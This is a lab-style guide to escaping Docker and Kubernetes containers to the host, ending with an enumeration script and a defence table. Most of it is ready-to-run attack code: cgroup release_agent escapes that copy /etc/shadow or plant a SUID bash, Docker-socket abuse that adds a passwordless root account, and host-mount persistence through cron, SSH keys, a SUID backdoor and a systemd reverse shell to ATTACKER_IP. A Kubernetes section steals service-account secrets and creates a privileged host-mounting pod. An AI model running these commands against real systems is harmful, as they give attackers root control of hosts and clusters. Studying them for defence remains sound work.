# Container Escape — Lab

## Overview

Break out of a Docker container to access the host system. All labs against your **own containers**.

---

## 1. Build Vulnerable Lab Containers

```bash
# Container 1: Privileged container (--privileged)
docker run --rm -it --name priv-escape --privileged ubuntu:22.04 bash

# Container 2: Specific capability (CAP_SYS_ADMIN)
docker run --rm -it --name cap-escape --cap-add=SYS_ADMIN --security-opt apparmor=unconfined ubuntu:22.04 bash

# Container 3: Docker socket mounted
docker run --rm -it --name socket-escape -v /var/run/docker.sock:/var/run/docker.sock ubuntu:22.04 bash

# Container 4: Host root filesystem mounted
docker run --rm -it --name host-mount -v /:/host ubuntu:22.04 bash

# Container 5: SYS_PTRACE capability
docker run --rm -it --name ptrace-escape --cap-add=SYS_PTRACE --pid=host ubuntu:22.04 bash

# Container 6: Kubernetes-style (service account mount)
docker run --rm -it --name k8s-escape \
    -v /var/run/secrets/kubernetes.io/serviceaccount:/var/run/secrets/kubernetes.io/serviceaccount:ro \
    ubuntu:22.04 bash
```

---

## 2. Container Enumeration

Run these commands inside the container to understand your position:

```bash
# Are we in a container?
cat /proc/1/cgroup | grep docker
ls -la /.dockerenv 2>/dev/null && echo "In Docker container"

# What's our user?
whoami
id

# What caps do we have?
cat /proc/self/status | grep Cap

# Decode capabilities hex values
capsh --decode="$(grep CapEff /proc/self/status | awk '{print $2}')" 2>/dev/null

# Alternative: check via Python
python3 -c "
import os
caps = os.popen('grep CapEff /proc/self/status').read().strip().split()[1]
print(f'CapEff hex: {caps}')
print(f'CapEff dec: {int(caps, 16)}')
# Cap bit 21 = SYS_ADMIN, bit 19 = SYS_PTRACE, etc.
"

# Check for docker socket
ls -la /var/run/docker.sock 2>/dev/null

# Check mounted volumes
mount
cat /proc/self/mountinfo

# Check available devices
ls -la /dev/
lsblk 2>/dev/null
fdisk -l 2>/dev/null

# Check processes (host or container?)
ps aux

# Check host from container networking
ip route
cat /etc/hosts
cat /etc/resolv.conf

# Check for Kubernetes service account
ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null

# Check for container runtime socket
ls -la /run/containerd/containerd.sock 2>/dev/null
ls -la /run/crio/crio.sock 2>/dev/null

# Check Seccomp
grep Seccomp /proc/self/status

# Check AppArmor
cat /proc/self/attr/current 2>/dev/null
```

### Capability bit reference

| Capability | Bit | Danger |
|---|---|---|
| CAP_CHOWN | 0 | Change file ownership |
| CAP_DAC_OVERRIDE | 1 | Bypass file read/write/execute checks |
| CAP_DAC_READ_SEARCH | 2 | Bypass file read/directory search checks |
| CAP_FOWNER | 3 | Bypass file ownership checks |
| CAP_SETUID | 7 | Become any UID |
| CAP_SETGID | 6 | Become any GID |
| CAP_NET_RAW | 13 | Raw sockets, packet injection |
| CAP_SYS_PTRACE | 19 | ptrace any process |
| CAP_SYS_ADMIN | 21 | Mount, namespace ops, cgroups |
| CAP_SYS_MODULE | 16 | Load kernel modules |
| CAP_SYS_RAWIO | 17 | Direct I/O port access |
| CAP_SETFCAP | 31 | Set file capabilities |

---

## 3. Privileged Container Escape

A `--privileged` container has all capabilities enabled and access to all host devices. This is effectively root on the host.

### Method 1: Mount host disk directly

```bash
# Find host disk devices
ls -la /dev/sd* /dev/vd* /dev/xvd* /dev/nvme* 2>/dev/null
fdisk -l 2>/dev/null

# Mount the host root filesystem
mkdir -p /mnt/host
# Try common partition types
mount /dev/sda1 /mnt/host 2>/dev/null || \
mount /dev/vda1 /mnt/host 2>/dev/null || \
mount /dev/xvda1 /mnt/host 2>/dev/null || \
mount /dev/nvme0n1p1 /mnt/host 2>/dev/null

# If root filesystem is found
ls /mnt/host/bin/bash && echo "[+] HOST FILESYSTEM MOUNTED"
chroot /mnt/host /bin/bash
whoami   # root on host
hostname # host hostname, not container
```

### Method 2: nsenter to host namespaces

```bash
# If --pid=host is set (common with --privileged):
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
# Now you're in the host's root namespace with full access

# Check if PID 1 is accessible from container
ls /proc/1/root
```

### Method 3: cgroup notify_on_release (CAP_SYS_ADMIN)

This works even without `--privileged`, just with CAP_SYS_ADMIN and a writable cgroup:

```bash
# Create mount point and mount cgroup
mkdir -p /tmp/cgrp
mount -t cgroup -o memory cgroup /tmp/cgrp 2>/dev/null

# Create child cgroup
mkdir -p /tmp/cgrp/x

# Set release_agent (executed when cgroup is released)
echo 1 > /tmp/cgrp/x/notify_on_release

# Find the host path of the cgroup mount
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /proc/self/mountinfo)

# Set the release_agent to our command
echo "${host_path}/release_cmd" > /tmp/cgrp/release_agent

# Create the command script
cat > /release_cmd << 'SHEOF'
#!/bin/sh
# This executes on the HOST as root when the cgroup is released
cat /etc/shadow > /tmp/host_shadow
id > /tmp/host_id
SHEOF
chmod +x /release_cmd

# Trigger: add a process to the cgroup, then kill it
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"

# Read the output from the host
sleep 1
cat /tmp/host_shadow 2>/dev/null || echo "Check /tmp on host for output"
cat /tmp/host_id 2>/dev/null
```

### Method 4: Full cgroup escape script (one-liner style)

```bash
# Compact version of the cgroup escape
mkdir -p /tmp/cgrp && mount -t cgroup -o memory cgroup /tmp/cgrp && \
mkdir -p /tmp/cgrp/x && echo 1 > /tmp/cgrp/x/notify_on_release && \
host_p=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /proc/self/mountinfo) && \
echo "${host_p}/x.sh" > /tmp/cgrp/release_agent && \
echo '#!/bin/sh' > /x.sh && \
echo 'cp /bin/bash /tmp/hbash && chmod u+s /tmp/hbash' >> /x.sh && \
chmod +x /x.sh && \
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs" && sleep 1 && \
/tmp/hbash -p
```

---

## 4. CAP_SYS_ADMIN Escape with cgroup (non-privileged)

Even without full `--privileged`, if a container has `CAP_SYS_ADMIN` (capability bit 21) and the cgroup filesystem is writable, you can escape:

```bash
# 1. Verify we have SYS_ADMIN
capsh --decode=$(grep CapEff /proc/self/status | awk '{print $2}') | grep sys_admin

# 2. Verify cgroup is mountable
mount -t cgroup cgroup /mnt 2>/dev/null && echo "Cgroup mountable" && umount /mnt

# 3. Check AppArmor/SELinux — might block mount
cat /proc/self/attr/current
# If "unconfined" — no AppArmor restrictions
# If "docker-default" — AppArmor may block cgroup

# 4. Essential: apparmor must be disabled or unconfined
# Docker default AppArmor profile blocks cgroup release_agent
# Run with: --security-opt apparmor=unconfined

# 5. Execute the escape
mkdir -p /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp 2>/dev/null || mount -t cgroup -o memory cgroup /tmp/cgrp 2>/dev/null
mkdir -p /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /proc/self/mountinfo)
echo "${host_path}/cmd" > /tmp/cgrp/release_agent

cat > /cmd << 'EOF'
#!/bin/sh
id > ${host_path}/output
cat /etc/passwd >> ${host_path}/output
EOF
chmod +x /cmd

sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output 2>/dev/null
```

### Notes on cgroup escape reliability

- **Docker < 18.09**: No default AppArmor on cgroup, works out of the box
- **Docker >= 18.09**: Default AppArmor profile blocks `release_agent` write; needs `--security-opt apparmor=unconfined`
- **Kubernetes**: Depends on container runtime; containerd uses default seccomp profile
- If cgroup v2 (newer kernels), this method may not work; requires different approach

---

## 5. Docker Socket Mount Escape

If `/var/run/docker.sock` is mounted inside the container, you own the host.

```bash
# Verify socket access
ls -la /var/run/docker.sock
# crw-rw---- 1 root docker ... /var/run/docker.sock

# Check if we can communicate with it
curl --unix-socket /var/run/docker.sock http://localhost/version 2>/dev/null

# If docker CLI is available inside container
docker ps

# Method 1: Mount host filesystem via docker socket
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# You're root on the host

# Method 2: Run a privileged container
docker run --privileged --pid=host -v /:/host --rm -it alpine chroot /host

# Method 3: Execute command on host directly
docker run --rm -v /:/mnt alpine chroot /mnt sh -c "id; cat /etc/shadow"

# Method 4: If docker is not installed in container, use the API
# List containers
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | python3 -m json.tool

# Create a container via API
curl -s -X POST --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{
        "Image": "alpine",
        "Cmd": ["chroot", "/mnt", "sh", "-c", "echo root::0:0:root:/root:/bin/bash >> /mnt/etc/passwd && chroot /mnt sh"],
        "HostConfig": {"Binds": ["/:/mnt"], "Privileged": true}
    }' \
    http://localhost/containers/create

# Get container ID, start it
CONTAINER_ID="$(curl -s -X POST --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"Image":"alpine","Cmd":["chroot","/mnt","sh"],"HostConfig":{"Binds":["/:/mnt"],"Privileged":true}}' \
    http://localhost/containers/create | python3 -c 'import sys,json;print(json.load(sys.stdin)["Id"])')"

curl -s -X POST --unix-socket /var/run/docker.sock \
    http://localhost/containers/${CONTAINER_ID}/start
```

### If containerd socket is mounted

```bash
ls -la /run/containerd/containerd.sock
# Use ctr or crictl to interact (if available)
ctr --address /run/containerd/containerd.sock containers list 2>/dev/null

# If ctr is not installed, install it
apt-get update && apt-get install -y containerd 2>/dev/null
```

---

## 6. CAP_SYS_PTRACE Escape

With `CAP_SYS_PTRACE` (bit 19) and `--pid=host`, you can debug host processes and inject code.

```bash
# Verify we can see host processes
ps aux | head -20

# Verify SYS_PTRACE cap
capsh --decode=$(grep CapEff /proc/self/status | awk '{print $2}') | grep sys_ptrace

# Simple ptrace-based injection approach:
# Find a host process running as root
ps aux | grep root | grep -v "\[" | head -5

# Inject into a host process with gdb (if available)
# Target: a root process on the host
PID=$(ps aux | grep -m1 "^root.*sshd" | awk '{print $2}')
gdb -p $PID -batch -ex 'call (void)system("/bin/bash -c \"id > /tmp/ptrace_escape\"")'

# Or using a custom injector
cat > inject.c << 'CEOF'
#include <stdio.h>
#include <stdlib.h>
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/user.h>
#include <sys/types.h>
#include <dlfcn.h>

/*
 * This injector uses ptrace to inject a shared library
 * into a host process via __libc_dlopen_mode
 *
 * Compile: gcc -o inject inject.c -ldl
 * Usage: ./inject <target_pid>
 * Requires: CAP_SYS_PTRACE capability
 */

int main(int argc, char *argv[]) {
    if (argc < 2) {
        fprintf(stderr, "Usage: %s <pid>\n", argv[0]);
        return 1;
    }

    pid_t target = atoi(argv[1]);
    struct user_regs_struct oldregs, regs;

    // Attach to target
    if (ptrace(PTRACE_ATTACH, target, NULL, NULL) == -1) {
        perror("ptrace(ATTACH)");
        return 1;
    }
    waitpid(target, NULL, 0);

    // Save and get registers
    ptrace(PTRACE_GETREGS, target, NULL, &oldregs);
    memcpy(&regs, &oldregs, sizeof(regs));

    // We would need to allocate memory in the target and write shellcode
    // For educational purposes, the actual injection logic varies by arch
    printf("[*] Attached to PID %d. Registers saved.\n", target);
    printf("[*] RSP: 0x%llx, RIP: 0x%llx\n", regs.rsp, regs.rip);

    ptrace(PTRACE_DETACH, target, NULL, NULL);
    return 0;
}
CEOF

gcc -o inject inject.c -ldl
# Usage requires architecture-specific shellcode injection
```

**Note**: Real CAP_SYS_PTRACE exploitation requires architecture-aware shellcode injection (syscall-based or library injection). This is a non-trivial technique that goes beyond what fits in a lab document. The concept demonstrates the attack surface.

---

## 7. Host Volume Mount Escape

If a host directory is mounted into the container:

```bash
# Check mounted volumes
mount
df -h

# If /host or /mnt contains the host root filesystem:
ls /host/bin/bash 2>/dev/null && echo "Host root mounted at /host"
ls /mnt/bin/bash 2>/dev/null && echo "Host root mounted at /mnt"

# Escape via chroot
chroot /host /bin/bash
# You're root on host filesystem (but still in container namespaces)

# If you want to execute something on the actual host (not chroot):
# Write to cron
echo '* * * * * root cp /bin/bash /tmp/hbash && chmod u+s /tmp/hbash' >> /host/etc/crontab

# Write SSH authorized key
ssh-keygen -t rsa -f /tmp/escape_key -N "" 2>/dev/null
cat /tmp/escape_key.pub >> /host/root/.ssh/authorized_keys

# Overwrite a SUID binary
cp /bin/bash /host/usr/local/bin/backdoor
chmod u+s /host/usr/local/bin/backdoor

# Write a systemd service
cat > /host/etc/systemd/system/escape.service << 'EOF'
[Unit]
Description=Escape Service
[Service]
Type=oneshot
ExecStart=/bin/bash -c "/bin/bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"
[Install]
WantedBy=multi-user.target
EOF
```

---

## 8. Kubernetes Service Account Escape

When running in a Kubernetes pod, service account tokens can be used to access the K8s API.

```bash
# Check if we're in a Kubernetes pod
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace

# The token gives us access to the Kubernetes API
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NAMESPACE=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
API="https://kubernetes.default.svc"

# Check our permissions
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
    "$API/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" \
    -X POST -H "Content-Type: application/json" \
    -d '{"spec":{"resourceAttributes":{"verb":"list","resource":"pods"}}}' | python3 -m json.tool

# List pods in our namespace
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
    "$API/api/v1/namespaces/$NAMESPACE/pods" | python3 -m json.tool | grep -A5 '"name"'

# List secrets
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
    "$API/api/v1/namespaces/$NAMESPACE/secrets" | python3 -m json.tool

# If we have pod creation rights, create a privileged pod
cat > /tmp/escape-pod.json << 'EOF'
{
  "apiVersion": "v1",
  "kind": "Pod",
  "metadata": {
    "name": "escape-pod",
    "namespace": "NAMESPACE_PLACEHOLDER"
  },
  "spec": {
    "containers": [{
      "name": "escape",
      "image": "alpine",
      "command": ["/bin/sh", "-c", "cp /bin/sh /mnt/tmp/sh && chmod u+s /mnt/tmp/sh"],
      "volumeMounts": [{"name": "host", "mountPath": "/mnt"}],
      "securityContext": {"privileged": true}
    }],
    "volumes": [{"name": "host", "hostPath": {"path": "/"}}]
  }
}
EOF

# Replace namespace and create pod
sed -i "s/NAMESPACE_PLACEHOLDER/$NAMESPACE/" /tmp/escape-pod.json

curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -X POST -d @/tmp/escape-pod.json \
    "$API/api/v1/namespaces/$NAMESPACE/pods" | python3 -m json.tool

# If the pod is created and runs, you now have a SUID shell on the node
```

### Automated K8s enumeration with kubectl

```bash
# If kubectl is available in the container
kubectl auth can-i --list
kubectl get pods
kubectl get secrets
kubectl get nodes
kubectl get pods -o yaml | grep -i "hostPath\|privileged\|securityContext"
```

---

## 9. Full Container Escape Lab Script

```bash
#!/bin/bash
# container-escape-check.sh — run inside any container to check escape vectors

cat << 'BANNER'
=========================================
  CONTAINER ESCAPE LAB — Quick Check
=========================================
BANNER

OUT="/tmp/escape_check_$(hostname).txt"

{
echo "=== [1] CONTAINER DETECTION ==="
cat /proc/1/cgroup 2>/dev/null | head -3
[ -f /.dockerenv ] && echo "Docker detected (.dockerenv)" || echo "No .dockerenv"
[ -f /run/.containerenv ] && echo "Podman detected (.containerenv)" || echo "No .containerenv"
echo ""

echo "=== [2] USER IDENTITY ==="
id
echo ""

echo "=== [3] CAPABILITIES ==="
CAPS=$(grep CapEff /proc/self/status | awk '{print $2}')
echo "CapEff: $CAPS"
capsh --decode="$CAPS" 2>/dev/null | while IFS= read -r cap; do
    case "$cap" in
        *sys_admin*) echo "  [!] CAP_SYS_ADMIN — cgroup/mount escape possible" ;;
        *sys_ptrace*) echo "  [!] CAP_SYS_PTRACE — process injection possible" ;;
        *sys_module*) echo "  [!] CAP_SYS_MODULE — kernel module load possible" ;;
        *sys_rawio*) echo "  [!] CAP_SYS_RAWIO — I/O port access possible" ;;
        *net_raw*) echo "  [!] CAP_NET_RAW — packet capture possible" ;;
        *dac_override*) echo "  [!] CAP_DAC_OVERRIDE — bypass file permissions" ;;
        *dac_read_search*) echo "  [!] CAP_DAC_READ_SEARCH — read any file" ;;
        *setuid*) echo "  [!] CAP_SETUID — become any UID" ;;
    esac
done
echo ""

echo "=== [4] DOCKER SOCKET ==="
if [ -S /var/run/docker.sock ]; then
    echo "  [!] Docker socket found — FULL HOST CONTROL"
    curl -s --unix-socket /var/run/docker.sock http://localhost/version 2>/dev/null | head -1
else
    echo "  Not present"
fi

if [ -S /run/containerd/containerd.sock ]; then
    echo "  [!] Containerd socket found"
fi

echo ""

echo "=== [5] PRIVILEGED CHECK ==="
if fdisk -l 2>/dev/null | head -3 | grep -q "Disk /"; then
    echo "  [!] Can list disks — likely privileged container"
fi

if ip link add dummy0 type dummy 2>/dev/null; then
    echo "  [!] Can create network interfaces — CAP_NET_ADMIN"
    ip link del dummy0 2>/dev/null
fi

echo ""

echo "=== [6] HOST MOUNTS ==="
mount | grep -E "(/host|/mnt)" | grep -v "proc\|sys\|tmp\|dev"
echo ""

echo "=== [7] HOST DEVICE ACCESS ==="
ls -la /dev/sd* /dev/vd* /dev/xvd* /dev/nvme* 2>/dev/null | head -5
echo ""

echo "=== [8] KUBERNETES SERVICE ACCOUNT ==="
if [ -f /var/run/secrets/kubernetes.io/serviceaccount/token ]; then
    echo "  [!] Running in Kubernetes"
    echo "  Namespace: $(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null)"
    echo "  Token: $(head -c 50 /var/run/secrets/kubernetes.io/serviceaccount/token)..."
else
    echo "  Not in Kubernetes"
fi

echo ""

echo "=== [9] PROCESS NAMESPACE ==="
if ls /proc/1/root/bin/bash >/dev/null 2>&1; then
    PID1_CMDLINE=$(cat /proc/1/cmdline 2>/dev/null | tr '\0' ' ')
    echo "  PID 1: $PID1_CMDLINE"
    if echo "$PID1_CMDLINE" | grep -q "systemd\|init"; then
        echo "  [!] PID 1 is systemd — likely PID namespace is host"
    fi
fi

echo ""

echo "=== [10] SECCOMP STATUS ==="
grep Seccomp /proc/self/status
echo "  (0=disabled, 1=strict, 2=filter)"
echo ""

echo "=== [11] APPARMOR STATUS ==="
cat /proc/self/attr/current 2>/dev/null || echo "  Not available"
echo ""

echo "=== [12] CGROUP VERSION ==="
if [ -f /sys/fs/cgroup/cgroup.controllers ]; then
    echo "  Cgroup v2 (unified) — cgroup release_agent escape unlikely"
else
    echo "  Cgroup v1 (legacy) — cgroup release_agent escape possible"
fi

} > "$OUT"

cat "$OUT"
echo ""
echo "[+] Full report saved to: $OUT"
```

---

## Defense Against Container Escape

| Defense | What It Stops |
|---|---|
| Don't run containers as `--privileged` | Most escapes — equivalent to root on host |
| Drop all capabilities, add only needed | Capability-based escapes (SYS_ADMIN, SYS_PTRACE) |
| `--security-opt=no-new-privileges` | SUID/setuid-based privilege escalation inside container |
| Read-only root filesystem (`--read-only`) | Writing to mounted volumes, tampering with container |
| Seccomp profiles (default Docker) | Blocks syscalls like mount, ptrace on unneeded processes |
| AppArmor profile (Docker default) | Blocks write to /proc/*/release_agent (prevents cgroup escape) |
| User namespaces | Root in container != root on host (UID 0 maps to high UID outside) |
| Never mount docker.sock | Docker socket access = full host control |
| Don't mount host directories unnecessarily | Volume mount escape via cron, SSH keys, service files |
| Kubernetes Pod Security Standards (restricted) | Prevents privileged pods, hostPath volumes, hostPID |
| `--pid=host` never unless absolutely needed | Prevents ptrace-based attacks on host processes |
| Image scanning (Trivy, Grype, Snyk) | Vulnerabilities in container base images |

---

## Security Notes

- **Privileged containers** are the most dangerous — they're root-equivalent on the host
- **Never mount docker.sock** inside a container — it's a root-equivalent backdoor
- **CAP_SYS_ADMIN + unconfined AppArmor** is sufficient for full escape on most systems
- **Always use seccomp, AppArmor/SELinux, and drop all capabilities by default**
- **Use rootless containers** (Podman rootless, Docker rootless) — even if the container is "root", it maps to an unprivileged user on the host
- After this lab: scan your own containers with `docker scout quickview` or `trivy image NAME`
- Test your containers against this script: run `container-escape-check.sh` inside each production container
